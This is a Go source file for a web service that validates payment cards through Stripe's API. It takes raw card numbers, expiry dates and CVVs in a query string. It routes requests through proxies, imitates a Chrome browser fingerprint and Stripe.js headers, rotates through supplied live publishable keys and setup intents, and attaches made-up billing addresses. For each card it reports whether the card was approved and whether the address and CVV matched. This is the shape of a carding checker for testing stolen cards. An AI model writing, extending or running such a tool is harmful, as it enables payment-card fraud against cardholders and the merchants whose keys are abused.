// avs_api.go — Stripe AVS + CVV checker API
//
// Endpoint:
//   GET /?CC|MM|YY|CVV&proxy=host:port:user:pass&pk=pk_live_xxx&si=si_xxx:secret_yyy
//
// Query params:
//   card    — CC|MM|YY|CVV (pipe-separated, no key name)
//   proxy   — host:port:user:pass or host:port or http://... (optional)
//   pk      — Stripe publishable key pk_live_xxx / pk_test_xxx (falls back to STRIPE_PKS env)
//   si      — Setup Intent for AVS/CVV (si_id:client_secret, falls back to STRIPE_SETUP_INTENTS env)
//
// Returns JSON:
//   {"avs":"Y","cvv":"M","response":"APPROVED","gateway":"Stripe Auth","message":"...","time":"1.2s"}

package main

import (
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net/http"
	"net/url"
	"os"
	"strings"
	"sync/atomic"
	"time"

	fhttp "github.com/bogdanfinn/fhttp"
	tlsclient "github.com/bogdanfinn/tls-client"
	"github.com/bogdanfinn/tls-client/profiles"
)

var (
	envPKs    []string
	envSIs    []string
	pkCounter uint64
	addrIdx   uint64
)

func loadEnv() {
	if env := os.Getenv("STRIPE_PKS"); env != "" {
		for _, pk := range strings.Split(env, ",") {
			pk = strings.TrimSpace(pk)
			if pk != "" {
				envPKs = append(envPKs, pk)
			}
		}
	}
	if env := os.Getenv("STRIPE_SETUP_INTENTS"); env != "" {
		for _, si := range strings.Split(env, ",") {
			si = strings.TrimSpace(si)
			if si != "" && strings.Contains(si, ":") {
				envSIs = append(envSIs, si)
			}
		}
	}
	log.Printf("Env fallback loaded: %d PKs, %d setup intents", len(envPKs), len(envSIs))
}

var testAddresses = []struct {
	line1, zip, city, state, country string
}{
	{"123 Main Street", "10001", "New York", "NY", "US"},
	{"456 Oak Avenue", "90210", "Beverly Hills", "CA", "US"},
	{"789 Pine Road", "60601", "Chicago", "IL", "US"},
	{"21 Jump Street", "30301", "Atlanta", "GA", "US"},
	{"88 Liberty Ave", "10004", "New York", "NY", "US"},
}

func buildProxyURL(raw string) string {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return ""
	}
	if !strings.Contains(raw, "://") {
		raw = "http://" + raw
	}
	u, err := url.Parse(raw)
	if err != nil {
		return ""
	}
	if u.User == nil {
		parts := strings.Split(u.Host, ":")
		if len(parts) == 4 {
			return fmt.Sprintf("http://%s:%s@%s:%s", parts[2], parts[3], parts[0], parts[1])
		}
	}
	return raw
}

func newClient(proxyURL string) (tlsclient.HttpClient, error) {
	opts := []tlsclient.HttpClientOption{
		tlsclient.WithTimeoutSeconds(25),
		tlsclient.WithClientProfile(profiles.Chrome_120),
		tlsclient.WithNotFollowRedirects(),
		tlsclient.WithInsecureSkipVerify(),
	}
	if proxyURL != "" {
		opts = append(opts, tlsclient.WithProxyUrl(proxyURL))
	}
	return tlsclient.NewHttpClient(tlsclient.NewNoopLogger(), opts...)
}

func getStr(m map[string]interface{}, key string) string {
	v, ok := m[key]
	if !ok {
		return ""
	}
	s, ok := v.(string)
	if !ok {
		return ""
	}
	return s
}

func mapAVS(line1, postal string) string {
	switch {
	case line1 == "pass" && postal == "pass":
		return "Y"
	case line1 == "pass":
		return "A"
	case postal == "pass":
		return "Z"
	case line1 == "fail" && postal == "fail":
		return "N"
	case line1 == "fail" || postal == "fail":
		return "N"
	}
	return "U"
}

func mapCVV(cvc string) string {
	switch cvc {
	case "pass":
		return "M"
	case "fail":
		return "N"
	}
	return "U"
}

type Result struct {
	AVS      string `json:"avs"`
	CVV      string `json:"cvv"`
	Response string `json:"response"`
	Gateway  string `json:"gateway"`
	Message  string `json:"message"`
	Time     string `json:"time"`
}

func checkCard(card, proxy, pkOverride, siOverride string) Result {
	parts := strings.Split(card, "|")
	if len(parts) != 4 {
		return Result{AVS: "U", CVV: "U", Response: "BAD_CARD",
			Gateway: "Stripe Auth", Message: "invalid card format"}
	}
	cc, mm, yy, cvv := parts[0], parts[1], parts[2], parts[3]
	if len(yy) == 2 {
		yy = "20" + yy
	}

	client, err := newClient(buildProxyURL(proxy))
	if err != nil {
		return Result{AVS: "U", CVV: "U", Response: "PROXY_ERROR",
			Gateway: "Stripe Auth", Message: err.Error()}
	}

	t0 := time.Now()

	pks := envPKs
	if pkOverride != "" {
		pks = []string{pkOverride}
	}
	if len(pks) == 0 {
		return Result{AVS: "U", CVV: "U", Response: "NO_PK",
			Gateway: "Stripe Auth", Message: "no Stripe PK available"}
	}

	sis := envSIs
	if siOverride != "" {
		sis = []string{siOverride}
	}

	for i := 0; i < len(pks); i++ {
		pk := pks[int(atomic.AddUint64(&pkCounter, 1))%len(pks)]
		addr := testAddresses[int(atomic.AddUint64(&addrIdx, 1))%len(testAddresses)]

		form := url.Values{}
		form.Set("type", "card")
		form.Set("card[number]", cc)
		form.Set("card[exp_month]", mm)
		form.Set("card[exp_year]", yy)
		form.Set("card[cvc]", cvv)
		form.Set("billing_details[address][line1]", addr.line1)
		form.Set("billing_details[address][postal_code]", addr.zip)
		form.Set("billing_details[address][city]", addr.city)
		form.Set("billing_details[address][state]", addr.state)
		form.Set("billing_details[address][country]", addr.country)

		req, err := fhttp.NewRequest("POST", "https://api.stripe.com/v1/payment_methods",
			strings.NewReader(form.Encode()))
		if err != nil {
			continue
		}
		req.Header.Set("Authorization", "Bearer "+pk)
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		req.Header.Set("Accept", "application/json")
		req.Header.Set("Origin", "https://js.stripe.com")
		req.Header.Set("Referer", "https://js.stripe.com/")

		resp, err := client.Do(req)
		if err != nil {
			continue
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()

		var data map[string]interface{}
		if err := json.Unmarshal(body, &data); err != nil {
			continue
		}

		timeStr := fmt.Sprintf("%.2fs", time.Since(t0).Seconds())

		if errObj, ok := data["error"].(map[string]interface{}); ok {
			code := getStr(errObj, "code")
			declineCode := getStr(errObj, "decline_code")
			message := getStr(errObj, "message")
			response := strings.ToUpper(code)
			if declineCode != "" {
				response = strings.ToUpper(code) + ":" + strings.ToUpper(declineCode)
			}
			return Result{
				AVS:      "U",
				CVV:      "U",
				Response: response,
				Gateway:  "Stripe Auth",
				Message:  message,
				Time:     timeStr,
			}
		}

		pmID := getStr(data, "id")
		if pmID == "" {
			continue
		}

		avsCode := "U"
		cvvCode := "U"
		message := "Payment Method Added Successfully"

		if len(sis) > 0 {
			si := sis[int(atomic.AddUint64(&pkCounter, 1))%len(sis)]
			siParts := strings.Split(si, ":")
			if len(siParts) == 2 {
				siID := siParts[0]
				siSecret := siParts[1]

				confirmForm := url.Values{}
				confirmForm.Set("payment_method", pmID)
				confirmForm.Set("client_secret", siSecret)

				confirmURL := fmt.Sprintf("https://api.stripe.com/v1/setup_intents/%s/confirm", siID)
				req2, err := fhttp.NewRequest("POST", confirmURL,
					strings.NewReader(confirmForm.Encode()))
				if err == nil {
					req2.Header.Set("Authorization", "Bearer "+pk)
					req2.Header.Set("Content-Type", "application/x-www-form-urlencoded")
					req2.Header.Set("Accept", "application/json")
					req2.Header.Set("Origin", "https://js.stripe.com")
					req2.Header.Set("Referer", "https://js.stripe.com/")

					resp2, err2 := client.Do(req2)
					if err2 == nil {
						body2, _ := io.ReadAll(resp2.Body)
						resp2.Body.Close()

						var data2 map[string]interface{}
						if json.Unmarshal(body2, &data2) == nil {
							if attempt, ok := data2["latest_attempt"].(map[string]interface{}); ok {
								if pmd, ok := attempt["payment_method_details"].(map[string]interface{}); ok {
									if cardDetails, ok := pmd["card"].(map[string]interface{}); ok {
										if checks, ok := cardDetails["checks"].(map[string]interface{}); ok {
											avsCode = mapAVS(
												getStr(checks, "address_line1_check"),
												getStr(checks, "address_postal_code_check"),
											)
											cvvCode = mapCVV(getStr(checks, "cvc_check"))
										}
									}
								}
							}
						}
					}
				}
			}
		}

		return Result{
			AVS:      avsCode,
			CVV:      cvvCode,
			Response: "APPROVED",
			Gateway:  "Stripe Auth",
			Message:  message,
			Time:     timeStr,
		}
	}

	return Result{
		AVS: "U", CVV: "U", Response: "API_ERROR",
		Gateway: "Stripe Auth",
		Message: "All PKs failed",
		Time:    fmt.Sprintf("%.2fs", time.Since(t0).Seconds()),
	}
}

func handler(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")

	raw := r.URL.RawQuery
	if raw == "" {
		json.NewEncoder(w).Encode(Result{Response: "MISSING_PARAMS", Gateway: "Stripe Auth"})
		return
	}

	parts := strings.Split(raw, "&")
	card, _ := url.QueryUnescape(parts[0])
	var proxy, pk, si string

	for _, p := range parts[1:] {
		kv := strings.SplitN(p, "=", 2)
		if len(kv) != 2 {
			continue
		}
		val, _ := url.QueryUnescape(kv[1])
		switch kv[0] {
		case "proxy":
			proxy = val
		case "pk":
			pk = val
		case "si":
			si = val
		}
	}

	res := checkCard(card, proxy, pk, si)
	json.NewEncoder(w).Encode(res)
}

func main() {
	loadEnv()
	port := os.Getenv("AVS_PORT")
	if port == "" {
		port = os.Getenv("PORT")
	}
	if port == "" {
		port = "8082"
	}
	http.HandleFunc("/", handler)
	http.HandleFunc("/health", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		w.Write([]byte(`{"status":"ok"}`))
	})
	log.Printf("AVS API listening on :%s", port)
	log.Fatal(http.ListenAndServe(":"+port, nil))
}
